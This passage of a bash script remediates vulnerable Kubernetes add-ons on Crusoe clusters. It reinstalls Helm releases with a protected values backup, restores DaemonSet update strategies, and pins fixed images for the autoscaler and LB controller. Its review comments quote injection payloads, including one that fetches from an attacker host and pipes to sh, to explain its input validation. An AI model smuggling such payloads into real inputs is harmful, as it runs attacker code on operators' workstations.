          od_failed="$od_failed $ds ($(tr -d '\n' < "$tmp/err"))"
          manual "$name: the upgrade may have dropped updateStrategy OnDelete from DaemonSet $ns/$ds; set it back: $(kubectl_cmd) -n $ns patch daemonset $ds --type merge -p '{\"spec\":{\"updateStrategy\":{\"type\":\"OnDelete\",\"rollingUpdate\":null}}}'"
        else
          note "$name: restored updateStrategy OnDelete on DaemonSet $ds after the upgrade"
        fi
      done
    fi
  else
    # keep the user-supplied values (not the chart defaults) across the reinstall;
    # they were fetched and checked above, before anything was changed.
    # Save them outside $tmp first: a failed or interrupted uninstall can leave
    # the release gone, and the EXIT trap deletes $tmp.
    backup=$(backup_path "$name")
    # SAFE WRITE (found by review, 2026-11-24: the backup name is
    # predictable — a cksum of the API URL — and `cp` into an existing
    # file truncates it, so in a shared directory an attacker could
    # pre-create the name and read the credentials, or symlink it to a
    # victim file. mktemp creates a NEW file the attacker cannot own,
    # and mv -f replaces atomically without following symlinks).
    # the CWD must pass the recovery gate BEFORE the backup is
    # written and the irreversible uninstall runs (found by review,
    # 2026-11-25: a group-writable directory made the first run write
    # the backup and uninstall, and the re-run's trusted_backup gate
    # refuse that same backup — the recovery could never finish)
    if ! cwd_trusted; then
      result "$BAD" "$name" "the current directory is group- or world-writable (or not owned by $(id -u)), so the values backup the recovery needs could not be trusted there; nothing changed. Re-run from a private directory"
      failures=$((failures+1)); continue
    fi
    backup_tmp=$(mktemp "./${name}-values-backup.XXXXXX") || {
      result "$BAD" "$name" "cannot create a backup file in the current directory, nothing changed. Run the script from a writable directory"
      failures=$((failures+1)); continue
    }
    # the uninstall is irreversible, so it must not run unless the backup exists
    # (and the destination must be a REGULAR file — found by review,
    # 2026-11-24: mv -f does not replace a directory or a symlink to one,
    # it moves the source INSIDE and exits 0, so a pre-planted directory
    # at the predictable name swallowed the backup, the uninstall ran
    # with no backup at the expected path, and the only copy of the
    # user's values sat inside a directory the attacker owns)
    if [[ -e "$backup" && ! -f "$backup" ]]; then
      rm -f "$backup_tmp"
      result "$BAD" "$name" "cannot save its values: $backup exists and is not a regular file, nothing changed. Remove it and re-run, or run the script from a different directory"
      failures=$((failures+1)); continue
    fi
    if ! ( umask 077; cp "$tmp/$name-values.yaml" "$backup_tmp" ) 2>"$tmp/err" || ! mv -f "$backup_tmp" "$backup" 2>>"$tmp/err"; then
      rm -f "$backup_tmp"
      result "$BAD" "$name" "cannot save its values to $backup, nothing changed: $(tr -d '\n' < "$tmp/err"). Run the script from a writable directory"
      failures=$((failures+1)); continue
    fi
    if ! hm uninstall "$release" -n "$ns" --wait --timeout "$TIMEOUT" >/dev/null 2>"$tmp/err"; then
      # helm deletes the release's resources before it waits, and purges the
      # history even when the wait fails, so the release may already be gone.
      if survivor=$(save_verified_chart "$chart_tgz" "$name" "$fixed"); then
        # the hint's -f must point at a PRIVATE mktemp copy, not the
        # predictable $backup path (found by review, 2026-11-25: the
        # backup name is a cksum of the API URL and the CWD may be
        # shared; an attacker with write access to the directory can
        # replace the file between this print and the operator's paste,
        # and the pasted helm install runs with no confirmation and
        # no registry/pin guard — the same TOCTOU the recovery branch
        # already defends against at its own hint)
        hint_vals=""
        if keep=$(keep_dir); then
          hint_vals="$keep/${name}-values.yaml"
        fi
        if [[ -n "$hint_vals" ]] && ( umask 077; cp "$tmp/$name-values.yaml" "$hint_vals" ) 2>/dev/null; then
          result "$BAD" "$name" "helm uninstall reported an error, so the release may already be removed: $(tr -d '\n' < "$tmp/err"). Its values are saved in $hint_vals and the verified chart is in $survivor (both may contain credentials; delete them once the reinstall is done); retry with: $(helm_cmd) install $release $survivor -n $ns -f $hint_vals — the tgz is the copy this run already verified against its sha256 pin (a re-run also re-verifies and completes the reinstall itself)"
        else
          rm -f "$hint_vals"
          result "$BAD" "$name" "helm uninstall reported an error, so the release may already be removed: $(tr -d '\n' < "$tmp/err"). Its values are saved in $backup (it may contain credentials; delete it once the reinstall is done); the verified chart is in $survivor — re-run this script to re-verify and complete the reinstall (do not paste an install command pointing at $backup; its name is predictable and a shared directory can swap it)"
        fi
      else
        result "$BAD" "$name" "helm uninstall reported an error, so the release may already be removed: $(tr -d '\n' < "$tmp/err"). Its values are saved in $backup (it may contain credentials; delete it once the reinstall is done); the verified chart could not be saved next to it — re-run this script to re-verify and complete the reinstall"
      fi
      failures=$((failures+1)); continue
    fi
    note "uninstalled; installing chart $fixed (up to $TIMEOUT)"
    if ! hm install "$release" "$chart_tgz" -n "$ns" -f "$tmp/$name-values.yaml" --wait --timeout "$TIMEOUT" >/dev/null 2>"$tmp/err"; then
      # the failed install already created the DaemonSets with the
      # chart-default strategy, so the OnDelete restore must run HERE
      # too (found by review, 2026-11-25: the restore only ran after a
      # successful install, so a timeout left RollingUpdate in place
      # and a later chart change rolled the node-plugin pods)
      for ds in $od_names; do
        if ! k "$ns" patch daemonset "$ds" --type merge -p '{"spec":{"updateStrategy":{"type":"OnDelete","rollingUpdate":null}}}' >/dev/null 2>&1; then
          manual "$name: the failed reinstall may have left DaemonSet $ns/$ds on the chart-default updateStrategy; set OnDelete back before any later chart change: $(kubectl_cmd) -n $ns patch daemonset $ds --type merge -p '{\"spec\":{\"updateStrategy\":{\"type\":\"OnDelete\",\"rollingUpdate\":null}}}'"
        else
          note "$name: restored updateStrategy OnDelete on DaemonSet $ds after the failed install"
        fi
      done
      if survivor=$(save_verified_chart "$chart_tgz" "$name" "$fixed"); then
        # same mktemp'd hint copy as the uninstall-error branch above
        hint_vals=""
        if keep=$(keep_dir); then
          hint_vals="$keep/${name}-values.yaml"
        fi
        if [[ -n "$hint_vals" ]] && ( umask 077; cp "$tmp/$name-values.yaml" "$hint_vals" ) 2>/dev/null; then
          result "$BAD" "$name" "uninstalled, but installing chart $fixed failed: $(tr -d '\n' < "$tmp/err"). Its values are saved in $hint_vals and the verified chart is in $survivor (both may contain credentials; delete them once the reinstall is done); retry with: $(helm_cmd) uninstall $release -n $ns ; $(helm_cmd) install $release $survivor -n $ns -f $hint_vals — the uninstall first (a failed install --wait leaves a 'failed' release record holding the name); the tgz is the copy this run already verified against its sha256 pin (a re-run also re-verifies and completes the reinstall itself)"
        else
          rm -f "$hint_vals"
          result "$BAD" "$name" "uninstalled, but installing chart $fixed failed: $(tr -d '\n' < "$tmp/err"). Its values are saved in $backup (it may contain credentials; delete it once the reinstall is done); the verified chart is in $survivor — re-run this script to re-verify and complete the reinstall (do not paste an install command pointing at $backup; its name is predictable and a shared directory can swap it)"
        fi
      else
        result "$BAD" "$name" "uninstalled, but installing chart $fixed failed: $(tr -d '\n' < "$tmp/err"). Its values are saved in $backup (it may contain credentials; delete it once the reinstall is done); the verified chart could not be saved next to it — re-run this script to re-verify and complete the reinstall"
      fi
      failures=$((failures+1)); continue
    fi
    # KEEP the values backup on success (found by review, 2026-11-25:
    # the rollback of a reinstall needs it as the downgrade's input —
    # deleting it here made --rollback print "no values backup from
    # that run is present" after a successful apply. The backup is
    # 0600, ownership-gated and cluster-scoped by name; the README
    # tells the operator to delete it once they are satisfied.)
    DS_CACHE_KEY=""
    # CMK patches OnDelete onto some DaemonSets outside the chart, so the
    # reinstall drops it; put it back on every DaemonSet that had it. The pods
    # are already on the new version, so this restarts nothing.
    for ds in $od_names; do
      if k "$ns" patch daemonset "$ds" --type merge -p '{"spec":{"updateStrategy":{"type":"OnDelete","rollingUpdate":null}}}' >/dev/null 2>"$tmp/err"; then
        note "kept updateStrategy OnDelete on DaemonSet $ds"
      else
        # capture THIS failure's message (found by review, 2026-11-24:
        # $tmp/err is truncated by the next iteration's patch, so a
        # later success emptied it and the FAIL line printed "()" —
        # the real error was lost)
        od_failed="$od_failed $ds ($(tr -d '\n' < "$tmp/err"))"
        manual "$name: the reinstall dropped updateStrategy OnDelete from DaemonSet $ns/$ds; set it back: $(kubectl_cmd) -n $ns patch daemonset $ds --type merge -p '{\"spec\":{\"updateStrategy\":{\"type\":\"OnDelete\",\"rollingUpdate\":null}}}'"
      fi
    done
  fi

  # Verify: the release is deployed at the fixed chart, and no DaemonSet is left
  # running the old image.
  info=$(hm list -n "$ns" --deployed --failed --pending --uninstalling --filter "^${release}\$" -o json 2>/dev/null)
  chart=$(json_field chart <<<"$info"); app=$(json_field app_version <<<"$info")
  # the re-patch above bumps metadata.generation; the generation check
  # in behind_daemonsets would flag a DaemonSet whose controller has not
  # observed the bump yet, so wait for the controllers to catch up
  # before reading the status (found by review, 2026-11-24: the verify
  # ran straight after the patch and could report "still run the old
  # version" with a bogus manual pod-deletion step while the pods were
  # already on the new version)
  ds_wait_synced "$ns" "$release"
  DS_CACHE_KEY=""   # the verify reads live data, not the wait's last snapshot
  ds_probe "$ns" "$release" || true
  od=$(behind_daemonsets "$ns" "$release" OnDelete); ru=$(behind_daemonsets "$ns" "$release" rolling)
  if [[ -n "$DS_PROBE_FAILED" ]]; then
    result "$BAD" "$name" "helm reported success, but $DS_PROBE_FAILED, so the pods were not verified. Check: $(kubectl_cmd) -n $ns get pods -o wide"
    failures=$((failures+1))
  elif [[ "${chart#"$name"-}" != "$fixed" ]]; then
    result "$BAD" "$name" "helm reported success but the release is at ${chart:-nothing}; check: $(helm_cmd) -n $ns history $release"
    failures=$((failures+1))
  elif [[ -n "$od" ]]; then
    result "$BAD" "$name" "chart is now $fixed$(ver_label "$app"), but these DaemonSets use updateStrategy OnDelete and still run the old version on some pods:$od. Manual action needed: $(ondelete_step "$ns")"
    manual "$name: in namespace $ns, for$od: $(ondelete_step "$ns")"
    failures=$((failures+1))
  elif [[ -n "$ru" ]]; then
    result "$BAD" "$name" "chart is now $fixed$(ver_label "$app"), but the rollout of these DaemonSets has not finished:$ru. Check why the pods are not updated: $(kubectl_cmd) -n $ns get pods -o wide"
    failures=$((failures+1))
  elif [[ -n "$od_failed" ]]; then
    result "$BAD" "$name" "chart is now $fixed$(ver_label "$app"), but updateStrategy OnDelete could not be set back on:$od_failed. Manual action needed: see the list below"
    failures=$((failures+1))
  else
    result "$OK" "$name" "fixed: chart $fixed$(ver_label "$app"), all pods ready"
    applied=$((applied+1))
  fi
done

# ---------- image bumps (kubectl) ----------
wanted() { # $1 add-on name: true unless --only excludes it
  [[ ${#ONLY[@]} -eq 0 ]] && return 0
  local o; for o in "${ONLY[@]}"; do [[ "$o" == "$1" ]] && return 0; done
  return 1
}

# set_image NAME NS DEPLOY CONTAINER IMAGE FROM: set a Deployment's container
# image (or dry-run it), wait for the rollout, and verify it
set_image() {
  local name="$1" ns="$2" deploy="$3" container="$4" image="$5" from="$6" live ready
  # the tag, for messages: strip any @sha256: digest, then take the last colon
  local tag="${image%%@*}"; tag="${tag##*:}"
  if [[ "$MODE" == list ]]; then
    result "$SKIP" "$name" "not fixed; will set image $from → $tag in $ns/$deploy"
    skipped=$((skipped+1)); return
  fi
  if [[ "$MODE" == dry-run ]]; then
    if k "$ns" set image "deployment/$deploy" "$container=$image" --dry-run=server -o name >/dev/null 2>"$tmp/err"; then
      result "$OK" "$name" "image $tag accepted by the API server (dry run); would set image $from → $tag in $ns/$deploy"
      applied=$((applied+1))
    else
      result "$BAD" "$name" "image change rejected: $(tr -d '\n' < "$tmp/err")"; failures=$((failures+1))
    fi
    return
  fi
  log_debug "$name: setting image $from → $tag in $ns/$deploy"
  if ! k "$ns" set image "deployment/$deploy" "$container=$image" >/dev/null 2>"$tmp/err"; then
    result "$BAD" "$name" "image change rejected, nothing changed: $(tr -d '\n' < "$tmp/err")"
    failures=$((failures+1)); return
  fi
  note "image set; waiting for the rolling restart (up to $TIMEOUT)"
  if ! k "$ns" rollout status "deployment/$deploy" --timeout="$TIMEOUT" >/dev/null 2>"$tmp/err"; then
    result "$BAD" "$name" "rollout did not finish within $TIMEOUT; check: $(kubectl_cmd) -n $ns get pods ; roll back with: $(kubectl_cmd) -n $ns rollout undo deployment/$deploy"
    failures=$((failures+1)); return
  fi
  live=$(k "$ns" get deployment "$deploy" -o jsonpath="{.spec.template.spec.containers[?(@.name==\"$container\")].image}")
  ready=$(k "$ns" get deployment "$deploy" -o jsonpath='{.status.readyReplicas}')
  replicas=$(k "$ns" get deployment "$deploy" -o jsonpath='{.spec.replicas}' 2>/dev/null)
  # API-server strings must be numbers before they reach -eq/-ge
  # (found by review, 2026-11-25: same arithmetic-injection vector as
  # the minor check — a hostile endpoint returning readyReplicas
  # "a[$(id>/tmp/pwned)]" ran the command locally)
  for v in "$ready" "$replicas"; do
    [[ -z "$v" || "$v" =~ ^[0-9]+$ ]] || { ready=""; replicas=""; break; }
  done
  # a Deployment scaled to 0 is a CORRECT fix (found by review,
  # 2026-11-24: readyReplicas is omitted at replicas 0, so the old check
  # reported FAIL plus a rollout-undo hint for a spec that already holds
  # the fixed, digest-pinned image — the next scale-up runs it. Customers
  # scale the autoscaler to 0 to pause autoscaling; an LB controller can
  # sit at 0 too.)
  if [[ "$live" == "$image" && ${replicas:-1} -eq 0 ]]; then
    result "$OK" "$name" "fixed: image $tag in $ns/$deploy (Deployment scaled to 0; the fixed image runs on the next scale-up)"
    applied=$((applied+1))
  elif [[ "$live" == "$image" && ${ready:-0} -ge 1 ]]; then
    result "$OK" "$name" "fixed: image $tag in $ns/$deploy, $ready pod(s) ready"
    applied=$((applied+1))
  else
    result "$BAD" "$name" "rolled out but verification failed (image ${live:-?}, ${ready:-0} ready); roll back with: $(kubectl_cmd) -n $ns rollout undo deployment/$deploy"
    failures=$((failures+1))
  fi
}

# ----- cluster-autoscaler -----
if wanted cluster-autoscaler; then
  name=cluster-autoscaler ns=crusoe-system deploy=cluster-autoscaler container=cluster-autoscaler
  minor="${server#v}"; minor="${minor#*.}"; minor="${minor%%.*}"
  # the server's gitVersion is UNTRUSTED (found by review, 2026-11-25:
  # minor went straight into [[ "$minor" -lt 33 ]], and bash evaluates
  # both sides of -lt as arithmetic — a hostile API server returning
  # gitVersion "v1.a[$(curl -s attacker/x|sh)]" ran the command on the
  # operator's workstation. Only a plain number is accepted; anything
  # else is a FAIL, not a silent 0.)
  if [[ ! "$minor" =~ ^[0-9]+$ ]]; then
    result "$BAD" "$name" "cannot parse the Kubernetes minor version from the API server (gitVersion '$server'), so the autoscaler check cannot run. Re-run this script; a persistent failure means the cluster version is newer than this script knows"
    failures=$((failures+1))
  else
  fixed=$(ca_fixed_tag "$minor")
  # Report "not installed" only when the Deployment itself is missing: a
  # different container name (the upstream chart uses <cloudProvider>-cluster-
  # autoscaler) must not make a vulnerable autoscaler look absent.
  ca_present=no
  ca_skip=no
  if ! k "$ns" get deployment "$deploy" -o name >/dev/null 2>"$tmp/err"; then
    # NotFound = absent; anything else is a probe failure (found by
    # review, 2026-11-24: an RBAC denial or API timeout read as "not
    # installed", DEBUG-tier, exit 0 — the same bug fixed for cilium
    # and the nvidia operators)
    if ! grep -q "NotFound" "$tmp/err" 2>/dev/null; then
      result "$BAD" "$name" "cannot read the Deployment $ns/$deploy, so it was not checked: $(tr -d '\n' < "$tmp/err"). Re-run this script; if it persists, check the error above and your cluster access"
      failures=$((failures+1)); ca_skip=yes
    else
      skip_absent "$SKIP" "$name" "not installed (no Deployment $ns/$deploy)"
    fi
  else
    ca_present=yes
    containers=$(k "$ns" get deployment "$deploy" -o jsonpath='{range .spec.template.spec.containers[*]}{.name}{" "}{end}' 2>/dev/null)
    if [[ " $containers " != *" $container "* ]]; then
      set -- $containers
      if [[ $# -eq 1 ]]; then
        note "$name: container $container not found, using the Deployment's only container $1"
        container="$1"
      else
        result "$BAD" "$name" "cannot tell which container to update (expected $container, found: $containers). Inspect the Deployment with the kubectl command above and update the image manually"
        failures=$((failures+1)); ca_present=no
      fi
    fi
  fi
  if [[ $ca_skip == yes ]]; then
    :
  elif [[ $ca_present == yes ]]; then
  image=$(k "$ns" get deployment "$deploy" -o jsonpath="{.spec.template.spec.containers[?(@.name==\"$container\")].image}" 2>/dev/null)
  # strip any @sha256: digest before splitting on the tag's colon
  image_ref="${image%%@*}"
  tag="${image_ref##*:}"
  # 1.34.3-crusoe.3 -> 1.34.3.3, so ver_ge compares the crusoe build number too
  ca_ver() { local t="${1%%@*}"; echo "${t/-crusoe./.}"; }
  # same major.minor (found by review, 2026-11-24: %%.* compared only
  # the MAJOR, so a higher minor line's pre-fix build was reported as
  # fixed; the minor is compared explicitly now)
  ca_same_minor() { local a="${1%%-*}"; a="${a%.*}"; local b="${2%%-*}"; b="${b%.*}"; [[ "$a" == "$b" ]]; }
  if [[ -z "$image" ]]; then
    result "$BAD" "$name" "cannot read the image of $ns/$deploy/$container. Re-run this script; if it persists, check the error above and your cluster access"; failures=$((failures+1))
  elif [[ "$MODE" == rollback ]]; then
    result "$NA" "$name" "image bumps are not rolled back by this script; to go back, run: $(kubectl_cmd) -n $ns rollout undo deployment/$deploy"
    na=$((na+1))
  elif [[ -n "$fixed" && "${image_ref%:*}" == "$CA_IMAGE_REPO" ]] \
       && ca_same_minor "$tag" "$fixed" \
       && ver_ge "$(ca_ver "$tag")" "$(ca_ver "$fixed")"; then
    # same major.minor, >= the fixed patch (found by review,
    # 2026-11-24: the old form required the same patch too, so a NEWER
    # patch like 1.34.4-crusoe.1 fell through to "a different autoscaler
    # release" and was counted as a FAIL; and the first fix's %%.*
    # compared only the MAJOR, so a higher minor line's pre-fix build
    # was reported as fixed. The minor is compared explicitly now: a
    # newer patch on the same minor almost certainly has the fix; a
    # different minor is a different release and keeps its refusal.)
    if ! rollout_complete "$ns" "$deploy"; then
      result "$BAD" "$name" "the spec of $ns/$deploy already holds $tag (at or newer than the fixed $fixed) but the rollout has not finished (${RC_AVAIL} available, ${RC_UPDATED} updated, ${RC_TOTAL} pods); the previous run's image change may still be rolling or stuck. Check: $(kubectl_cmd) -n $ns get pods ; roll back with: $(kubectl_cmd) -n $ns rollout undo deployment/$deploy"
      failures=$((failures+1))
    else
      result "$OK" "$name" "already on image $tag in $ns/$deploy, which is at or newer than the fixed $fixed"; skipped=$((skipped+1))
    fi
  else
    why=""
    cmkv2_refusal "it is managed by the Crusoe control plane (CMKv2), which pins its image"
    if [[ -n "$why" ]]; then
      :
    elif [[ -z "$fixed" && "$minor" -lt 33 ]]; then
      # below 1.33 NO fixed image will ever come (the header's contract:
      # "There is no fixed image for clusters below 1.33"), so this is
      # not a wait-for-it gap — the remediation is a Kubernetes upgrade,
      # and the run must not exit 0 pretending otherwise (found by
      # review, 2026-11-24: the WARN said a fix was coming "yet",
      # contradicting the documented FAIL for these clusters)
      why="there is no fixed autoscaler image for Kubernetes 1.$minor and none is planned; upgrade Kubernetes to 1.33 or later first"
    elif [[ -z "$fixed" ]]; then
      # 1.36+: no fixed image for this minor YET is a platform gap, not
      # a blocked remediation: the script could not act either way, and
      # the e2e matrix runs 1.36 by default, where this is the expected
      # state until the autoscaler team publishes a 1.36 image (found
      # by review, 2026-11-24: as a FAIL it was not in the harness's
      # documented refusals, so every 1.36 cell failed at the survey
      # stage). WARN = advice, same contract as the CMKv2 refusals.
      warn_result "$WARN" "$name" "not updated: there is no fixed autoscaler image for Kubernetes 1.$minor yet. The autoscaler is an add-on you manage — see the add-on docs (https://docs.crusoe.ai/orchestration/cmk/cmk-addons/#supported-add-ons)"
      manual "$name: no fixed autoscaler image exists for Kubernetes 1.$minor yet — the autoscaler is an add-on you manage; see the add-on docs (https://docs.crusoe.ai/orchestration/cmk/cmk-addons/#supported-add-ons)"
      why="no fixed autoscaler image for Kubernetes 1.$minor yet"
    elif [[ "${image_ref%:*}" != "$CA_IMAGE_REPO" ]]; then
      why="it runs $image, not from $CA_IMAGE_REPO (a private registry, or not Crusoe's autoscaler)"
    elif ! ca_same_minor "$tag" "$fixed"; then
      # a different upstream release line needs a matching manifest, not just an image
      # (found by review, 2026-11-24: the OK path compares the MINOR —
      # "a newer patch on the same minor almost certainly has the fix" —
      # but this refusal compared the full patch level, so a NEWER patch
      # on the same minor was refused as "a different autoscaler release"
      # while an older patch on it was accepted; both checks now agree
      # that the minor is the release line)
      why="it runs $tag, a different autoscaler release line than the fixed $fixed for Kubernetes 1.$minor"
    fi
    if [[ "$why" == "no fixed autoscaler image for Kubernetes 1.$minor yet" ]]; then
      :  # already reported above (WARN + manual hint); nothing more to do
    elif [[ -n "$why" ]]; then
      # CMKv2-managed is ADVICE (the control plane owns the fix): WARN,
      # not FAIL — same contract as the watch-agent refusal
      if [[ $cmkv2 == yes ]]; then
        warn_result "$WARN" "$name" "not updated: $why. The autoscaler is an add-on you manage — see the add-on docs (https://docs.crusoe.ai/orchestration/cmk/cmk-addons/#supported-add-ons)"
        manual "$name: on a CMKv2 cluster the image is pinned by the control plane — coordinate the update with whoever manages the cluster"
      else
        result "$BAD" "$name" "not updated: $why. The autoscaler is an add-on you manage — see the add-on docs (https://docs.crusoe.ai/orchestration/cmk/cmk-addons/#supported-add-ons)"; failures=$((failures+1))
      fi
    else
      set_image "$name" "$ns" "$deploy" "$container" "$CA_IMAGE_REPO:$fixed@$(ca_fixed_digest "$fixed")" "$tag"
    fi
  fi
  fi
  fi
fi

# ----- crusoe-lb-controller -----
if wanted crusoe-lb-controller; then
  name=crusoe-lb-controller
  # customer-installed under any release name and namespace: find it by image.
  # The image string is free-form (the API server does not validate its format,
  # so it can hold the | delimiter or a newline and forge a line naming another
  # Deployment), and kubectl jsonpath has no regex filter (client-go supports
  # ==, not =~). So the listing is only used to find candidates, and no
  # candidate is trusted: its namespace, Deployment and container must be
  # DNS-1123 names, and its image, re-read from the API server by container
  # name, must be a well-formed reference to the controller (any registry, so a
  # private mirror is still found and refused below rather than reported as
  # "not installed"). A forged line points at a Deployment whose real image is
  # not the controller, or is not a well-formed reference, so it is dropped.
  # Only the official repo ever reaches set_image: the repo check below refuses
  # a mirror with a cross.
  if ! listing=$(kc get deployments -A -o jsonpath='{range .items[*]}{.metadata.namespace}{"|"}{.metadata.name}{range .spec.template.spec.containers[*]}{"|"}{.name}{"|"}{.image}{end}{"\n"}{end}' 2>"$tmp/err"); then
    result "$BAD" "$name" "cannot list Deployments cluster-wide, so it was not checked: $(tr -d '\n' < "$tmp/err"). Re-run this script; if it persists, check the error above and your cluster access"
    failures=$((failures+1))
  else
  # candidates: namespace|deployment|container for each container whose image
  # mentions the controller (ns and name first, then name/image pairs)
  candidates=$(printf '%s\n' "$listing" | awk -F'|' '{ for (i=3; i<NF; i+=2) if ($(i+1) ~ /crusoe-load-balancer-controller/) print $1 "|" $2 "|" $i }' | sort -u)
  dns='^[a-z0-9]([-a-z0-9.]*[a-z0-9])?$'
  # a single image reference whose last path component is the controller, from
  # any registry (host[:port]/path); no whitespace, | or newline can match
  lb_any_re='^[A-Za-z0-9._:/-]+/crusoe-load-balancer-controller(:[A-Za-z0-9._-]+)?(@sha256:[0-9a-f]{64})?$'
  found=""; unreadable=""
  while IFS='|' read -r c_ns c_deploy c_ctr; do
    [[ -n "$c_ns" ]] || continue
    [[ "$c_ns" =~ $dns && "$c_deploy" =~ $dns && "$c_ctr" =~ $dns ]] || continue
    # a failed re-read must not look like "not installed"
    if ! c_img=$(k "$c_ns" get deployment "$c_deploy" -o jsonpath="{.spec.template.spec.containers[?(@.name==\"$c_ctr\")].image}" 2>"$tmp/err"); then
      unreadable="$unreadable $c_ns/$c_deploy ($(tr -d '\n' < "$tmp/err"))"
      continue
    fi
    [[ "$c_img" =~ $lb_any_re ]] || continue
    found="${found}${c_ns}|${c_deploy}|${c_ctr}|${c_img}"$'\n'
  done <<<"$candidates"
  count=$(printf '%s' "$found" | grep -c .)
  deploys=$(printf '%s' "$found" | awk -F'|' 'NF>=4 {print $1 "|" $2}' | sort -u | grep -c .)
  if [[ -n "$unreadable" ]]; then
    result "$BAD" "$name" "cannot read the image of:$unreadable, so it was not checked. Re-run this script; if it persists, check the error above and your cluster access"; failures=$((failures+1))
  elif [[ $count -eq 0 ]]; then
    skip_absent "$SKIP" "$name" "not installed (no Deployment runs the crusoe-load-balancer-controller image)"
  elif [[ $deploys -gt 1 ]]; then
    result "$BAD" "$name" "not updated: found $deploys Deployments running it; remove the extra copies and re-run"; failures=$((failures+1))
  else
    IFS='|' read -r ns deploy container image <<<"$(printf '%s' "$found" | head -1)"
    # more than one matching container in the same Deployment is ambiguous
    if [[ $count -gt 1 ]]; then
      result "$BAD" "$name" "not updated: $ns/$deploy has more than one container running it; inspect the Deployment with the kubectl command above and update the right container manually"; failures=$((failures+1))
    else
    # the image was re-read from the API server and validated above
    if [[ -z "$image" ]]; then
      result "$BAD" "$name" "cannot read the image of $ns/$deploy/$container. Re-run this script; if it persists, check the error above and your cluster access"; failures=$((failures+1))
    else
    tag="${image##*:}"; [[ "$image" == *@* || "$tag" == "$image" ]] && tag=""
    # the version actually running: a digest pinned in the spec (this script pins
    # one when it updates the image), else the tag, else for "latest" the pod's
    # image digest. The spec digest comes first so a re-run recognises the fixed
    # image even when no pod status is available.
    running=""
    spec_digest=""; [[ "$image" == *@sha256:* ]] && spec_digest="${image##*@sha256:}"
    [[ -n "$spec_digest" ]] && running=$(printf '%s\n' "$LB_DIGESTS" | sed -n "s/^\(v[0-9.]*\)=$spec_digest\$/\1/p")
    if [[ -n "$running" ]]; then
      :
    elif [[ "$tag" =~ ^v[0-9]+\.[0-9]+\.[0-9]+$ ]]; then
      running="$tag"
    else
      # server-side filtered by the Deployment's own selector (found
      # by review, 2026-11-24: the unfiltered jsonpath pulled every pod
      # object in the namespace — on a shared namespace like
      # kube-system that is (DaemonSets x nodes) pods, tens of MB, to
      # read one imageID; the same client-side-filtering problem the
      # csi_topology_collision fix addressed for Nodes)
      selector=$(k "$ns" get deployment "$deploy" -o jsonpath='{.spec.selector.matchLabels}' 2>/dev/null | tr -d '{}"' | tr ',' '\n' | sed 's/^ *//;s/ *: */=/' | paste -sd, -)
      pod_digest=""
      pod_digests=""
      if [[ -n "$selector" ]]; then
        # EVERY pod's digest, not the first (found by review,
        # 2026-11-25: with a floating tag each replica has whatever it
        # pulled at startup, so replicas can differ — head -1 read
        # only the first pod, and a new replica first in the listing
        # made the OK branch report fixed while a vulnerable replica
        # kept serving. The controller is fixed only when ALL digests
        # map to a version at or above LB_FIXED; the floor check uses
        # the LOWEST version found.)
        pod_digests=$(k "$ns" get pods -l "$selector" -o jsonpath="{range .items[*]}{range .status.containerStatuses[?(@.name==\"$container\")]}{.imageID}{\"\n\"}{end}{end}" 2>/dev/null \
                     | sed -n 's/.*crusoe-load-balancer-controller@sha256:\([0-9a-f]*\).*/\1/p')
        pod_digest=$(printf '%s\n' "$pod_digests" | head -1)
      fi
      running=""
      if [[ -n "$pod_digests" ]]; then
        lowest=""
        all_known=yes
        while IFS= read -r d; do
          [[ -z "$d" ]] && continue
          v=$(printf '%s\n' "$LB_DIGESTS" | sed -n "s/^\(v[0-9.]*\)=$d\$/\1/p")
          if [[ -z "$v" ]]; then
            all_known=no; break
          fi
          if [[ -z "$lowest" ]] || ver_ge "$lowest" "$v"; then
            lowest="$v"
          fi
        done <<<"$pod_digests"
        if [[ $all_known == yes ]]; then
          # running is the LOWEST version across replicas: the OK
          # branch's ver_ge then reports fixed only when every
          # replica is at or above LB_FIXED, and the floor check
          # below judges the oldest replica
          running="$lowest"
        fi
      fi
      # an unknown digest on the latest tag is REFUSED, not assumed
      # newest (found by review, 2026-11-24: the heuristic treated any
      # digest missing from the table as at least the newest known
      # version — but the table only covers v0.0.43+, and a long-lived
      # install still runs the image it pulled at startup, so a
      # pre-v0.0.43 digest on :latest read as fixed while the controller
      # was vulnerable. The digest cannot be dated from the cluster
      # alone; the honest answer is "cannot tell", which the refusal
      # below already reports with the digest for support to date.)
      # The LB image's OWN repo is what the guard keys on (found by
      # review, 2026-11-24: the first guard read image_ref — a variable
      # the AUTOSCALER block sets — crashing an --only
      # crusoe-lb-controller run and mis-comparing the repo).
    fi
    label="${running:-${tag:-$image}}"
    if [[ "$MODE" == rollback ]]; then
      result "$NA" "$name" "image bumps are not rolled back by this script; to go back, run: $(kubectl_cmd) -n $ns rollout undo deployment/$deploy"
      na=$((na+1))
    elif [[ -n "$running" ]] && ver_ge "$running" "$LB_FIXED"; then
      # the spec digest alone is not enough (found by review,
      # 2026-11-25: same rule as the autoscaler branch — a re-run must
      # not turn a failed rollout into OK while the old pod keeps
      # serving)
      if ! rollout_complete "$ns" "$deploy"; then
        result "$BAD" "$name" "the spec of $ns/$deploy already holds $running (which has the fix) but the rollout has not finished (${RC_AVAIL} available, ${RC_UPDATED} updated, ${RC_TOTAL} pods); the previous run's image change may still be rolling or stuck. Check: $(kubectl_cmd) -n $ns get pods ; roll back with: $(kubectl_cmd) -n $ns rollout undo deployment/$deploy"
        failures=$((failures+1))
      else
        result "$OK" "$name" "already on image $running in $ns/$deploy, which has the fix"; skipped=$((skipped+1))
      fi
    else
      why=""
      if [[ "${image%%[:@]*}" != "$LB_IMAGE_REPO" ]]; then
        why="it runs $image, not from $LB_IMAGE_REPO (likely a private registry mirror)"
      elif [[ -z "$running" ]]; then
        if [[ -n "$pod_digest" ]]; then
          why="cannot tell which version it runs (image $image, pod digest $pod_digest is not in the known table — it may be older than the fixed v$LB_FIXED or newer; contact support to date it)"
        else
          why="cannot tell which version it runs (image $image)"
        fi
      elif ! ver_ge "$running" "$LB_FLOOR"; then
        why="it runs $running, older than $LB_FLOOR; the versions in between rename load balancers and firewall rules"
      fi
      if [[ -n "$why" ]]; then
        result "$BAD" "$name" "not updated: $why. The autoscaler is an add-on you manage — see the add-on docs (https://docs.crusoe.ai/orchestration/cmk/cmk-addons/#supported-add-ons)"; failures=$((failures+1))
      else
        # pin the digest from LB_DIGESTS: the controller creates and deletes load
        # balancers and firewall rules with cloud credentials, so a moved tag
        # must not change what runs
        lb_digest=$(printf '%s\n' "$LB_DIGESTS" | sed -n "s/^$LB_FIXED=//p")
